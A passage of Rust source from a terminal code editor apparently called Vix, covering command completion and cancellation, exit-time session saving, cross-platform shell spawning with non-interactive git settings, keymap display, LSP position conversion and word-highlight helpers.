                CmdMsg::Done(code) => {
                    let code = code.unwrap_or(-1);
                    exit_code = code;
                    self.bottom_dock.push(format!("[exit {code}]"));
                    self.status = match self.finish_task_scan() {
                        0 => t!("status.command_done", code = code),
                        n => t!("status.command_done_problems", code = code, n = n),
                    }
                    .to_string();
                    let label = self
                        .running_command
                        .as_ref()
                        .map_or_default(|rc| rc.label.clone());
                    let note = t!("msg.command_finished", command = label, code = code).to_string();
                    if code == 0 {
                        self.messages.info(note);
                    } else {
                        self.messages.error(note);
                    }
                    if self.settings.accessibility.bell_on_command_done {
                        Self::ring_bell();
                    }
                    done = true;
                }
            }
        }
        if done {
            self.running_command = None;
            if self.flags.contains(AppFlags::TEST_CAPTURE) {
                self.finish_test_run(exit_code);
            }
            self.cmake_command_finished(exit_code);
            self.debug_prerequisite_finished(exit_code);
            // A finished command may have changed the working tree or HEAD (e.g.
            // git push/pull/checkout); refresh the cached git state, in the
            // background (T800a).
            self.request_git_refresh();
        }
    }

    /// Whether a command is currently running (the loop polls faster then).
    #[must_use]
    pub fn command_running(&self) -> bool {
        self.running_command.is_some()
    }

    /// Kill the running command, if any. Its `[exit N]` line still follows once
    /// the reader thread reaps it.
    fn cancel_command(&mut self) {
        if let Some(rc) = self.running_command.as_ref() {
            // Recover from a poisoned lock so cancellation still works after a
            // panic in the reader thread; the reader never holds this lock across
            // a blocking call, so `kill()` cannot block here.
            let _ = rc
                .child
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .kill();
            self.bottom_dock.push("[cancelled]".to_string());
            if self.flags.contains(AppFlags::TEST_CAPTURE) {
                self.flags.insert(AppFlags::TEST_CANCELLED);
            }
        }
    }

    /// Resolve a user-typed path: absolute paths as given, relative ones against the project
    /// root.
    fn resolve(&self, input: &str) -> PathBuf {
        let p = PathBuf::from(input);
        if p.is_absolute() {
            p
        } else {
            self.root.join(p)
        }
    }

    /// Persist settings and the session on exit; failures become a status
    /// message *and* an `eprintln!` (T544, Run H: `main` calls this after
    /// `ratatui::restore()` has already torn the TUI down, so a message only
    /// pushed to `self.messages` at this point can never actually render —
    /// unlike every other caller of `store_settings`/`save_session`, which
    /// run mid-session with a real frame still to come. `eprintln!` is the
    /// one channel that still reaches the user: stderr isn't touched by
    /// `ratatui::restore()`, so it survives in the terminal's scrollback).
    /// The `self.messages` push is kept too, for anything that inspects
    /// `App` state directly (tests, an embedder) without going through a
    /// real terminal session.
    pub fn on_exit(&mut self) {
        // Unsaved text outlives the process (T629).
        // A previewed undo state is not the user's text (T638).
        self.cancel_undo_tree();
        self.flush_hot_exit();
        self.lsp.shutdown();
        self.dap.stop();
        self.cancel_command();
        // The killed command's temp file goes now: its reader thread may not
        // get to finish before the process ends.
        if let Some(t) = self
            .running_command
            .as_ref()
            .and_then(|rc| rc.temp.as_ref())
        {
            t.remove();
        }
        #[cfg(feature = "ai")]
        if let Some(child) = self.ai_cli_child.take() {
            let _ = child
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .kill();
        }
        #[cfg(feature = "ai")]
        if let Some(t) = self.ai_cli_temp.upgrade() {
            t.remove();
        }
        // A native agent's turn is interrupted, and it and its tools stopped.
        #[cfg(feature = "ai-agents")]
        self.close_native_agents();
        if let Err(e) = self.save_session() {
            // This used to be `let _ = self.save_session();`, silently
            // discarding the error while the identically-shaped
            // `store_settings` two lines below was already handled properly.
            let msg = t!("msg.session_save_failed", error = e).to_string();
            eprintln!("{msg}");
            self.messages.push(Level::Warn, msg);
        }
        if let Err(e) = self.store_settings() {
            let msg = t!("msg.settings_save_failed", error = e).to_string();
            eprintln!("{msg}");
            self.messages.push(Level::Warn, msg);
        }
    }
}

/// Whether the terminal cell `(col, row)` lies inside `r`.
/// The Search in Workspace include-path regex that admits exactly the files
/// under `dir` (a subproject's workspace-root-relative directory, T800d):
/// `^` plus the escaped directory plus `/`, so `services/p2` never admits
/// `services/p20`. The search matches it against `/`-separated paths.
fn subproject_include_filter(dir: &str) -> String {
    let dir = dir.replace('\\', "/");
    format!("^{}/", regex::escape(dir.trim_end_matches('/')))
}

fn rect_contains(r: Rect, col: u16, row: u16) -> bool {
    col >= r.x && col < r.x.plus(r.width) && row >= r.y && row < r.y.plus(r.height)
}

impl App {
    /// Whether an `edit.*` action handled by `run_edit_action` changes the buffer.
    /// Default-deny: only copy/search/navigation/pure-selection are read-only-safe.
    fn edit_action_mutates(action: &str) -> bool {
        // Edit actions that never modify the buffer and so stay allowed in a read-only tab.
        // Anything not listed is treated as mutating (default-deny).
        const READ_ONLY_SAFE: &[&str] = &[
            "edit.copy",
            "edit.find",
            "edit.find_next",
            "edit.find_prev",
            "edit.go_first",
            "edit.go_last",
            "edit.match_bracket",
            "edit.select_all",
            "edit.select_all_occurrences",
            "edit.select_line",
            "edit.select_less",
            "edit.select_more",
            "edit.select_paragraph",
            "edit.select_section",
            "edit.column_select_down",
            "edit.column_select_up",
            "edit.split_selection_into_lines",
            "edit.select_regex_in_selection",
            "edit.undo_branch",
        ];
        !READ_ONLY_SAFE.contains(&action)
    }
}

/// Collect every leaf menu item with a keyboard accelerator (recursing into
/// submenus) into `add` as a (translated label, shortcut) pair. Feeds the
/// keyboard-shortcut overlay.
fn collect_menu_shortcuts(items: &[crate::menu::Item], add: &mut impl FnMut(String, String)) {
    for it in items {
        if let Some(sub) = it.submenu {
            collect_menu_shortcuts(sub, add);
        } else if !it.is_separator() && !it.shortcut.is_empty() {
            add(it.label(), it.shortcut.to_string());
        }
    }
}

/// Render any keymap's key token for display: strips `C-`/`S-`/`A-`
/// prefixes in order, each rendered as a named modifier, then the
/// remaining key uppercased (`"C-S-p"` → `"Ctrl Shift P"`; a bare `"C-f"`
/// → `"Ctrl F"`) — **only when at least one prefix was actually found**;
/// a token with none passes through completely unchanged, case included.
/// Handles every already-converted keymap uniformly, Emacs included
/// (T145 — a dedicated `emacs_key_display` used to exist, stripping only
/// a single leading prefix and never uppercasing a bare token; retired
/// once this loop's own "only uppercase after a real prefix" rule turned
/// out to already match it exactly). That "only if prefixed" rule is
/// load-bearing, not cosmetic: Emacs's chord-continuation bindings
/// (`C-x b`'s second key is the bare token `"b"`, not `"C-b"`) are real,
/// lowercase, unprefixed tokens — uppercasing them unconditionally would
/// have been a genuine display regression, caught only by actually
/// tracing what real Emacs tokens look like rather than assuming
/// "uppercase the key" was always safe.
fn modifier_token_display(k: &str) -> String {
    let mut rest = k;
    let mut parts = Vec::new();
    loop {
        if let Some(r) = rest.strip_prefix("C-") {
            parts.push("Ctrl");
            rest = r;
        } else if let Some(r) = rest.strip_prefix("S-") {
            parts.push("Shift");
            rest = r;
        } else if let Some(r) = rest.strip_prefix("A-") {
            parts.push("Alt");
            rest = r;
        } else {
            break;
        }
    }
    // Only uppercase the trailing key when a modifier prefix was actually
    // found — a bare token (no prefix at all) passes through verbatim,
    // matching the retired `emacs_key_display`'s fallback exactly. This
    // matters for real: Emacs's chord-continuation bindings (`C-x b`'s
    // second key, `"b"`) are bare, lowercase tokens with no prefix, and
    // every other keymap's tokens always carry at least a `C-` prefix, so
    // this changes nothing for them.
    if parts.is_empty() {
        return rest.to_string();
    }
    let key = rest.to_uppercase();
    parts
        .into_iter()
        .chain(std::iter::once(key.as_str()))
        .collect::<Vec<_>>()
        .join(" ")
}

/// Render a leader key fragment for display (`" "` → `SPC`).
fn display_key(k: &str) -> String {
    if k == " " {
        "SPC".to_string()
    } else {
        k.to_string()
    }
}

/// Build a `Command` that runs `script` as one shell command line where
/// `auth` runs it: `sh -c script` on a POSIX side, `cmd /C script` on
/// Windows (T547). The side is the authority's, not this machine's (T716):
/// a Windows client's SSH workspace runs `sh` on its POSIX remote.
/// Mirrors `toggle_terminal`'s own interactive-shell choice, but for the
/// "run one command line, capture its output" shape `run_command_in`/
/// `spawn_ai_cli` both need instead of an interactive PTY session.
///
/// On Windows this is `.raw_arg(script)`, deliberately not the ordinary
/// `.arg(script)` used on every other platform: `script` already carries
/// its own `cmd.exe`-flavored quoting (`cmd_double_quote`'s `"…"` around a
/// redirected file path, `run_command_in`'s `( … )` grouping), and `.arg`'s
/// automatic Windows argument escaping — designed for a called program
/// that parses its own argv the standard (MSVC CRT / `CommandLineToArgvW`)
/// way — re-escapes embedded `"` characters as `\"` in the literal command
/// line text on the way in. `cmd.exe`'s own `/C` handling does not use
/// that parsing at all (it strips a pair of outer quotes only when there
/// is no *other* quote character anywhere inside them), so the `\"` that
/// `.arg` had just introduced left `cmd.exe` seeing extra literal quotes
/// it didn't expect and never successfully running the command. Found via
/// a real Windows CI run: three tests whose `script` contains an embedded
/// `"…"` (everything through `spawn_ai_cli`, which always quotes its
/// stdin-redirect target) still hung even once T547's earlier
/// stdin-inheritance fix landed, while every test whose `script` has no
/// embedded quotes had already been passing. `raw_arg` appends `script`
/// to the command line completely unescaped — safe here because it is
/// already exactly the text `cmd.exe` itself should parse, not user input
/// reaching this function unquoted.
#[cfg(feature = "tasks")]
fn shell_command_for(posix: bool, script: &str) -> crate::authority::ProcessSpec {
    if posix {
        crate::authority::ProcessSpec::new("sh")
            .arg("-c")
            .arg(script)
    } else {
        crate::authority::ProcessSpec::new("cmd")
            .arg("/C")
            .raw_arg(script)
    }
}

#[cfg(feature = "tasks")]
fn shell_command(
    auth: &dyn crate::authority::Authority,
    script: &str,
) -> crate::authority::ProcessSpec {
    shell_command_for(auth.shell_is_posix(), script)
}

/// Apply the workspace's activated project environment (venv/direnv/mise;
/// T667) to a command about to run on this machine. A remote authority runs
/// the command elsewhere, where local paths and variables mean nothing, so it
/// is left alone.
#[cfg(feature = "tasks")]
fn apply_project_env(auth: &dyn crate::authority::Authority, command: &mut std::process::Command) {
    if !auth.is_local() {
        return;
    }
    vix_project_env::apply_to(|k, v| {
        match v {
            Some(v) => command.env(k, v),
            None => command.env_remove(k),
        };
    });
}

/// Start `script` in the platform shell in `dir` with stdin closed, stdout
/// piped and stderr discarded. `no_tty` also applies [`no_tty_prompts`]. This and
/// [`run_shell_filter`] are the only places Vix starts a shell, so a build
/// without `tasks` has none.
#[cfg(feature = "tasks")]
fn spawn_shell(script: &str, dir: &Path, no_tty: bool) -> std::io::Result<std::process::Child> {
    spawn_shell_on(&*crate::authority::current(), script, dir, no_tty)
}

/// [`spawn_shell`] under a chosen authority: the AI `cli` provider always
/// runs on this machine (T712), wherever the workspace is.
#[cfg(feature = "tasks")]
fn spawn_shell_on(
    auth: &dyn crate::authority::Authority,
    script: &str,
    dir: &Path,
    no_tty: bool,
) -> std::io::Result<std::process::Child> {
    let mut spec = shell_command(auth, script).current_dir(dir);
    if no_tty {
        spec = no_tty_prompts(spec);
    }
    let mut command = auth.command(&spec)?;
    apply_project_env(auth, &mut command);
    if no_tty {
        detach_from_tty(&mut command);
    }
    command
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null())
        .spawn()
}

/// What [`run_shell_filter`] collected from a command that ran to completion.
struct FilterOutput {
    /// Whether the command exited with status 0.
    success: bool,
    /// Everything the command wrote to stdout.
    stdout: Vec<u8>,
    /// Everything the command wrote to stderr.
    stderr: Vec<u8>,
}

/// Run `script` in the platform shell in `dir` as a filter: `input` goes to its
/// stdin, and its stdout and stderr are collected separately. Kills the command
/// and returns a `TimedOut` error if it runs longer than `timeout` (T659).
#[cfg(feature = "tasks")]
fn run_shell_filter(
    script: &str,
    dir: &Path,
    input: &[u8],
    timeout: std::time::Duration,
) -> std::io::Result<FilterOutput> {
    use std::io::{Read, Write};
    // Read a child's pipe to the end on its own thread, so a full stdout or stderr pipe can
    // never block the child while the other is waited on.
    fn drain<R: Read + Send + 'static>(r: Option<R>) -> std::thread::JoinHandle<Vec<u8>> {
        std::thread::spawn(move || {
            let mut buf = Vec::new();
            if let Some(mut r) = r {
                let _ = r.read_to_end(&mut buf);
            }
            buf
        })
    }
    let auth = crate::authority::current();
    let mut command = auth.command(&no_tty_prompts(
        shell_command(&*auth, script).current_dir(dir),
    ))?;
    apply_project_env(&*auth, &mut command);
    detach_from_tty(&mut command);
    let mut child = command
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()?;
    // Write stdin on its own thread so a command that fills its stdout pipe
    // before reading all of its input can't deadlock us.
    let stdin = child.stdin.take();
    let owned = input.to_vec();
    let writer = std::thread::spawn(move || {
        if let Some(mut w) = stdin {
            // A command that exits without reading its input closes the pipe;
            // that is not an error here.
            let _ = w.write_all(&owned);
        }
    });
    let stdout = drain(child.stdout.take());
    let stderr = drain(child.stderr.take());
    let started = std::time::Instant::now();
    let status = loop {
        if let Some(status) = child.try_wait()? {
            break status;
        }
        if started.elapsed() >= timeout {
            let _ = child.kill();
            let _ = child.wait();
            return Err(std::io::Error::new(
                std::io::ErrorKind::TimedOut,
                t!("msg.pipe_timed_out", seconds = timeout.as_secs()).to_string(),
            ));
        }
        std::thread::sleep(std::time::Duration::from_millis(5));
    };
    let _ = writer.join();
    Ok(FilterOutput {
        success: status.success(),
        stdout: stdout.join().unwrap_or_default(),
        stderr: stderr.join().unwrap_or_default(),
    })
}

/// Without `tasks` Vix never starts a shell.
#[cfg(not(feature = "tasks"))]
fn run_shell_filter(
    _script: &str,
    _dir: &Path,
    _input: &[u8],
    _timeout: std::time::Duration,
) -> std::io::Result<FilterOutput> {
    Err(std::io::Error::other(
        t!("msg.capability_missing", name = "tasks").to_string(),
    ))
}

/// Start `program` with `args` directly (no shell) in `dir`, its stdout and
/// stderr both feeding the returned pipe. The program is resolved against
/// `PATH` only. Used by [`App::run_argv_in`].
#[cfg(any(feature = "git", feature = "jj", feature = "oc"))]
fn spawn_argv(
    program: &str,
    args: &[&str],
    dir: &Path,
) -> std::io::Result<(std::process::Child, std::io::PipeReader)> {
    let (reader, writer) = std::io::pipe()?;
    let auth = crate::authority::current();
    let resolved = auth.which(program).map_or_else(
        || std::ffi::OsString::from(program),
        std::path::PathBuf::into_os_string,
    );
    let spec = crate::authority::ProcessSpec::new(resolved)
        .args(args)
        .current_dir(dir);
    let mut command = auth.command(&no_tty_prompts(spec))?;
    detach_from_tty(&mut command);
    command
        .stdin(std::process::Stdio::null())
        .stdout(writer.try_clone()?)
        .stderr(writer);
    let child = command.spawn()?;
    // `command` still owns the write ends; drop it so the reader sees EOF when
    // the child exits.
    drop(command);
    Ok((child, reader))
}

/// Without `tasks` Vix never starts a shell.
#[cfg(not(feature = "tasks"))]
fn spawn_shell(_script: &str, _dir: &Path, _no_tty: bool) -> std::io::Result<std::process::Child> {
    Err(std::io::Error::other(
        t!("msg.capability_missing", name = "tasks").to_string(),
    ))
}

/// Without `tasks` Vix never starts a shell.
#[cfg(all(feature = "ai", not(feature = "tasks")))]
fn spawn_shell_on(
    _auth: &dyn crate::authority::Authority,
    _script: &str,
    _dir: &Path,
    _no_tty: bool,
) -> std::io::Result<std::process::Child> {
    Err(std::io::Error::other(
        t!("msg.capability_missing", name = "tasks").to_string(),
    ))
}

/// Environment that stops a background VCS command (git, ssh, credential
/// helpers) from prompting on `/dev/tty` over vix's raw-mode UI (T570).
/// `GIT_SSH_COMMAND` is only added when the user hasn't chosen their own ssh.
#[cfg(feature = "tasks")]
fn no_tty_prompt_env(user_ssh_set: bool) -> Vec<(&'static str, &'static str)> {
    let mut env = vec![("GIT_TERMINAL_PROMPT", "0"), ("GCM_INTERACTIVE", "never")];
    if !user_ssh_set {
        env.push(("GIT_SSH_COMMAND", "ssh -o BatchMode=yes"));
    }
    env
}

/// Add [`no_tty_prompt_env`] to `spec`. It goes in the spec, not on the
/// `Command`, so a remote authority sets it on the remote side too (T712):
/// over SSH, a `Command`'s own environment only reaches the local `ssh`.
#[cfg(feature = "tasks")]
fn no_tty_prompts(spec: crate::authority::ProcessSpec) -> crate::authority::ProcessSpec {
    let user_ssh_set =
        std::env::var_os("GIT_SSH_COMMAND").is_some() || std::env::var_os("GIT_SSH").is_some();
    no_tty_prompt_env(user_ssh_set)
        .into_iter()
        .fold(spec, |spec, (k, v)| spec.env(k, v))
}

/// On Unix, a fresh process group, so the child (for a remote authority, the
/// local `ssh`) can't take terminal input (SIGTTIN) either. Over SSH there
/// is no remote terminal at all (`ssh -T`), so the remote command can't
/// prompt on one.
#[cfg(feature = "tasks")]
fn detach_from_tty(cmd: &mut std::process::Command) {
    #[cfg(unix)]
    {
        use std::os::unix::process::CommandExt;
        cmd.process_group(0);
    }
    // Elsewhere there is no process group to set.
    #[cfg(not(unix))]
    let _ = cmd;
}

/// Whether a command-output line is a VCS authentication failure that the
/// no-prompt environment turned from a prompt into an error (T570).
fn is_auth_failure_line(line: &str) -> bool {
    let l = line.to_ascii_lowercase();
    l.contains("terminal prompts disabled")
        || l.contains("permission denied (publickey")
        || l.contains("host key verification failed")
        || l.contains("could not read username")
        || l.contains("could not read password")
}

/// A short jump label for index `i`: `a`..`z`, then `aa`, `ab`, … (base-26 over
/// lowercase letters), so early lines get single-key labels.
fn jump_label(i: usize) -> String {
    if i < 26 {
        char::from((b'a').plus(u8::try_from(i).unwrap_or(0))).to_string()
    } else {
        let first = char::from((b'a').plus(u8::try_from(i.quot(26).minus(1)).unwrap_or(0)));
        let second = char::from((b'a').plus(u8::try_from(i % 26).unwrap_or(0)));
        format!("{first}{second}")
    }
}

/// The top-level menu index for an `Alt+letter` mnemonic, found by looking the
/// menu up by its `MenuDef.name` so adding or removing a top-level menu can't
/// shift the mnemonics. Vix=V, File=F, Edit=E, View=I (since "Vix"/"View" both
/// start with V), Go=N (since Git keeps Alt+G and Alt+J is the recent-locations
/// jump), Run=R, AI=A, DB=D, Git=G, Org=O, Tools=T, Help=H. JJ and Project have
/// no mnemonic (Alt+J is the recent-locations jump; Alt+P already means
/// `search.prev_selection` in the editor; see `global_shared_key`). `None` for
/// any other letter, or when the menu isn't in `defs` (the menu bar as shown:
/// not in this build, or AI hidden by `ai = "off"`).
fn menu_index_for_alt(defs: &[crate::menu::MenuDef], c: char) -> Option<usize> {
    let name = match c.to_ascii_lowercase() {
        'v' => "menu.vix",
        'f' => "menu.file",
        'e' => "menu.edit",
        'i' => "menu.view",
        'n' => "menu.go",
        'r' => "menu.run",
        'a' => "menu.ai",
        'd' => "menu.db",
        'g' => "menu.git",
        'o' => "menu.org",
        't' => "menu.tools",
        'h' => "menu.help",
        _ => return None,
    };
    defs.iter().position(|m| m.name == name)
}

/// The char offset within `code` of LSP position `(line, character)`, where
/// `character` is in the server's `enc` units. Out-of-range positions clamp.
fn lsp_pos_to_char(
    code: &crate::editor_core::code::Code,
    line: u32,
    character: u32,
    enc: crate::lsp_core::Encoding,
) -> usize {
    let line = usize::try_from(line).unwrap_or(usize::MAX);
    if line >= code.len_lines() {
        return code.len();
    }
    let line_start = code.line_to_char(line);
    let line_text = code.slice(line_start, line_start.plus(code.line_len(line)));
    line_start.plus(crate::lsp_core::position::col_to_char(
        &line_text, character, enc,
    ))
}

/// Apply LSP text edits to a plain string, resolving each `(line, character)`
/// range to a char offset (encoding-aware) and splicing highest-offset-first so
/// earlier offsets stay valid. Used for rename edits to files that may not be
/// open in an editor tab.
fn apply_edits_to_text(
    text: &str,
    enc: crate::lsp_core::Encoding,
    edits: &[(crate::lsp_core::Range, String)],
) -> String {
    // One resolver for every ranged edit: the edit plan's (T923).
    vix_edit_plan::Change::Ranges {
        encoding: workspace_edit::plan_encoding(enc),
        edits: workspace_edit::plan_ranges(edits),
    }
    .apply(text)
}

/// Whether `event` is a document-colors, document-links or color-presentation
/// reply (handled by `App::on_document_extras_event`).
fn is_doc_extras_event(event: &crate::lsp::LspEvent) -> bool {
    use crate::lsp::LspEvent;
    matches!(
        event,
        LspEvent::DocumentColors { .. }
            | LspEvent::DocumentLinks { .. }
            | LspEvent::ColorPresentations { .. }
    )
}

/// Convert a buffer char offset to an LSP `(line, character)` in `enc` units.
fn char_to_lsp_pos(
    code: &crate::editor_core::code::Code,
    char_offset: usize,
    enc: crate::lsp_core::Encoding,
) -> (u32, u32) {
    let offset = char_offset.min(code.len());
    let line = code.char_to_line(offset);
    let line_start = code.line_to_char(line);
    let line_text = code.slice(line_start, line_start.plus(code.line_len(line)));
    let character =
        crate::lsp_core::position::char_to_col(&line_text, offset.minus(line_start), enc);
    (u32::try_from(line).unwrap_or(u32::MAX), character)
}

/// The LSP wire number for a diagnostic severity (Error=1 … Hint=4).
fn severity_number(sev: crate::lsp_core::Severity) -> u8 {
    use crate::lsp_core::Severity;
    match sev {
        Severity::Error => 1,
        Severity::Warning => 2,
        Severity::Information => 3,
        Severity::Hint => 4,
    }
}

/// The underline color for a diagnostic severity.
fn severity_color(sev: crate::lsp_core::Severity) -> ratatui::style::Color {
    use crate::theme::Semantic;
    use ratatui::style::Color;
    match sev {
        crate::lsp_core::Severity::Error => state_color(Semantic::Error, Color::Red),
        crate::lsp_core::Severity::Warning => state_color(Semantic::Warning, Color::Yellow),
        crate::lsp_core::Severity::Information => state_color(Semantic::Info, Color::Cyan),
        crate::lsp_core::Severity::Hint => state_color(Semantic::Hint, Color::Blue),
    }
}

/// The text of the HTML-palette row cell at `rel_col` (columns measured from the
/// row's left edge): the glyph, the entity name, or the code point. The column
/// bands track the row format rendered by `ui::draw_html_panel`
/// (`"  {glyph:2}  {name:26}  {code}"`).
fn html_cell_at(e: &crate::html_character_picker::Entity, rel_col: usize) -> String {
    if rel_col < 6 {
        e.glyph.to_string()
    } else if rel_col < 34 {
        e.name.to_string()
    } else {
        e.code.to_string()
    }
}

/// Decode an image file into a `DynamicImage` the picker can turn into a
/// terminal protocol.
#[cfg(feature = "image")]
fn decode_image(path: &Path) -> Result<image::DynamicImage, String> {
    image::ImageReader::open(path)
        .map_err(|e| e.to_string())?
        .with_guessed_format()
        .map_err(|e| e.to_string())?
        .decode()
        .map_err(|e| e.to_string())
}

/// First match whose (char) start is at or after `from_char`, as char offsets.
/// Editor adapter: the first match of `re` at/after char offset `from_char` in
/// `t`'s buffer. Pure matching lives in [`crate::find_panel::next_match`].
fn next_match_from(t: &Tab, re: &Regex, from_char: usize) -> Option<(usize, usize)> {
    crate::find_panel::next_match(&t.text(), re, from_char)
}

/// Editor adapter: replace the single match at char offset `current.0` in `t`,
/// returning the char offset just past the inserted text (where searching should
/// resume). Pure replacement lives in [`crate::find_panel::replace_one`].
fn do_replace(
    t: &mut Tab,
    re: &Regex,
    regex: bool,
    template: &str,
    current: (usize, usize),
) -> usize {
    match crate::find_panel::replace_one(&t.text(), re, regex, template, current.0) {
        Some((new, resume)) => {
            t.editor.set_content(&new);
            resume
        }
        None => current.1,
    }
}

/// Recursively sum file sizes (in bytes) under `dir`, skipping `.git` and
/// `target` (the large generated trees) — mirrors [`count_files`]'s walk
/// exactly. Pure Rust so it works identically on every platform, rather than
/// shelling out to `du` (Run H, T549: `du` doesn't exist on stock Windows,
/// so the Workspace Dashboard's disk-size figure silently never populated
/// there). Best-effort: unreadable entries are skipped.
fn dir_size(dir: &Path, cancel: &std::sync::atomic::AtomicBool) -> u64 {
    if cancel.load(std::sync::atomic::Ordering::Relaxed) {
        return 0;
    }
    let auth = crate::authority::current();
    let Ok(entries) = auth.read_dir(dir) else {
        return 0;
    };
    let mut total = 0;
    for entry in entries {
        if cancel.load(std::sync::atomic::Ordering::Relaxed) {
            return total;
        }
        let name = entry.name();
        if name == ".git" || name == "target" {
            continue;
        }
        match entry.kind {
            crate::authority::FileKind::Dir => total = total.plus(dir_size(&entry.path, cancel)),
            crate::authority::FileKind::File => {
                total = total.plus(auth.symlink_metadata(&entry.path).map_or(0, |m| m.len));
            }
            _ => {}
        }
    }
    total
}

/// Recursively count regular files under `dir`, skipping `.git` and `target`
/// (the large generated trees). Best-effort: unreadable entries are skipped.
fn count_files(dir: &Path, cancel: &std::sync::atomic::AtomicBool) -> u64 {
    if cancel.load(std::sync::atomic::Ordering::Relaxed) {
        return 0;
    }
    let Ok(entries) = crate::authority::current().read_dir(dir) else {
        return 0;
    };
    let mut count = 0;
    for entry in entries {
        if cancel.load(std::sync::atomic::Ordering::Relaxed) {
            return count;
        }
        let name = entry.name();
        if name == ".git" || name == "target" {
            continue;
        }
        match entry.kind {
            crate::authority::FileKind::Dir => count = count.plus(count_files(&entry.path, cancel)),
            crate::authority::FileKind::File => count = count.plus(1),
            _ => {}
        }
    }
    count
}

/// The text of the line `ed`'s cursor is on — `vix-script`'s `current_line()`
/// (§ API v1). `CodeEditor` has no such accessor directly, only the pieces
/// (`code_ref`, `point`, `line_to_char`, `line_len`) to build one from.
#[cfg(feature = "script")]
fn script_current_line_text(ed: &crate::editor::CodeEditor) -> String {
    let code = ed.code_ref();
    let (row, _col) = code.point(ed.get_cursor());
    let start = code.line_to_char(row);
    ed.get_content_slice(start, start.plus(code.line_len(row)))
}

/// Hex color for a diff-gutter line mark (green add, yellow modify, red delete).
/// Commits in the repository at `root`, for the dashboard; always 0 in a build
/// without the `git` capability (nothing may spawn `git`).
#[cfg(feature = "git")]
fn repo_commit_count(root: &Path) -> u64 {
    crate::git::commit_count(root).unwrap_or(0)
}

/// See the `git` version above.
#[cfg(not(feature = "git"))]
fn repo_commit_count(_root: &Path) -> u64 {
    0
}

/// `path` relative to `base`, or `None` when it is not under it. A path
/// and a base can name the same place in two spellings: open tabs and
/// language servers hold canonical paths, while a workspace root given
/// through a symlink (macOS's `/tmp` is `/private/tmp`) or a symlinked
/// project directory is kept as given. So when the plain prefix does not
/// match, both sides are compared canonicalized through the workspace's
/// authority; a path that cannot be canonicalized (gone, or not yet created)
/// is compared as it is.
pub(crate) fn relative_under(base: &Path, path: &Path) -> Option<PathBuf> {
    if let Ok(rel) = path.strip_prefix(base) {
        return Some(rel.to_path_buf());
    }
    let auth = crate::authority::current();
    let canon = |p: &Path| auth.canonicalize(p).unwrap_or_else(|_| p.to_path_buf());
    canon(path)
        .strip_prefix(canon(base))
        .ok()
        .map(Path::to_path_buf)
}

/// The gutter sign for a line's git change mark: its color as a hex string
/// (the theme's state color, else Vix's own) and a glyph that tells the kind
/// apart without color -- `+` added, `~` modified, `_` deleted, as
/// vim-gitgutter draws them (`spec/accessibility`).
#[cfg(feature = "git")]
fn gutter_sign(mark: crate::git::LineMark) -> (std::borrow::Cow<'static, str>, &'static str) {
    use crate::theme::Semantic;
    match mark {
        crate::git::LineMark::Added => (state_hex(Semantic::Added, "#3fb950"), "+"),
        crate::git::LineMark::Modified => (state_hex(Semantic::Modified, "#d29922"), "~"),
        crate::git::LineMark::Deleted => (state_hex(Semantic::Deleted, "#f85149"), "_"),
    }
}

/// `state`'s color in the active theme as `#rrggbb`, else `fallback`.
pub(crate) fn state_hex(
    state: crate::theme::Semantic,
    fallback: &'static str,
) -> std::borrow::Cow<'static, str> {
    match crate::theme::semantic(state) {
        Some(ratatui::style::Color::Rgb(r, g, b)) => format!("#{r:02x}{g:02x}{b:02x}").into(),
        _ => fallback.into(),
    }
}

/// `state`'s color in the active theme, else `fallback`.
pub(crate) fn state_color(
    state: crate::theme::Semantic,
    fallback: ratatui::style::Color,
) -> ratatui::style::Color {
    crate::theme::semantic(state).unwrap_or(fallback)
}

/// Replace the char range `[span.0, span.1)` with `replacement` (whole-buffer
/// rebuild, mirroring [`do_replace`]), leaving the cursor after the new text.
fn replace_char_span(t: &mut Tab, span: (usize, usize), replacement: &str) {
    let content = t.text();
    let bs = t.editor.code_ref().char_to_byte(span.0);
    let be = t.editor.code_ref().char_to_byte(span.1);
    let mut new = String::with_capacity(content.len().plus(replacement.len()));
    new.push_str(content.get(..bs).unwrap_or(""));
    new.push_str(replacement);
    new.push_str(content.get(be..).unwrap_or(""));
    t.editor.set_content(&new);
    t.editor
        .set_cursor(span.0.plus(replacement.chars().count()));
}

/// Move the cursor to a match, select it, and add a search highlight mark.
fn highlight_match(t: &mut Tab, cs: usize, ce: usize, area: Rect) {
    t.editor.set_cursor(cs);
    t.editor.set_selection(Some(Selection::new(cs, ce)));
    t.editor.set_marks(vec![(cs, ce, SEARCH_MARK)]);
    t.editor.focus(&area);
}

/// Minimum editor width handed to the code editor. Its `focus()` computes
/// `visible_width - 10` and underflows (panics) when the area is narrower than
/// the line-number gutter plus that step, so we never pass it a smaller width.
const MIN_EDITOR_WIDTH: u16 = 20;

#[cfg(test)]
#[path = "app_tests_r2a.rs"]
mod app_tests_r2a;
#[cfg(test)]
#[path = "app/root_relative_tests.rs"]
mod root_relative_tests;

#[cfg(test)]
#[path = "app_tests_r3a.rs"]
mod app_tests_r3a;

#[cfg(test)]
#[path = "app_tests_r4a.rs"]
mod app_tests_r4a;

/// Most occurrences Highlight Word marks (T852).
const WORD_HIGHLIGHT_CAP: usize = 500;

/// Most entries Position History (`App::nav_history`) keeps; the oldest go
/// first. Vim's jumplist keeps 100 the same way (T830).
pub(crate) const NAV_HISTORY_CAP: usize = 100;

/// How many lines past the visible rows, each way, Highlight Word looks for
/// occurrences (T852): nothing shows a total count, so a word found once
/// on screen does not read the rest of the buffer.
const WORD_HIGHLIGHT_REACH: usize = 3000;
/// Lines searched per step outward from the visible rows (T852).
const WORD_HIGHLIGHT_STEP: usize = 256;

/// Char ranges of the whole-word occurrences of `word` Highlight Word marks
/// (T852), sorted by position: those on the lines of `view` (the visible
/// rows) first; then, when `cursor_line` is outside them, those within as
/// many lines of the cursor (where the next frame scrolls to); then outward
/// from the view, alternately above (nearest first) and below, in steps of
/// [`WORD_HIGHLIGHT_STEP`] lines, at most [`WORD_HIGHLIGHT_REACH`] lines
/// each way. Stops at [`WORD_HIGHLIGHT_CAP`] occurrences. Each search
/// covers whole lines, so a match is whole-word exactly as it is over the
/// whole text (`word` holds no line break).
fn word_marks_near(
    rope: &ropey::Rope,
    word: &str,
    view: std::ops::Range<usize>,
    cursor_line: usize,
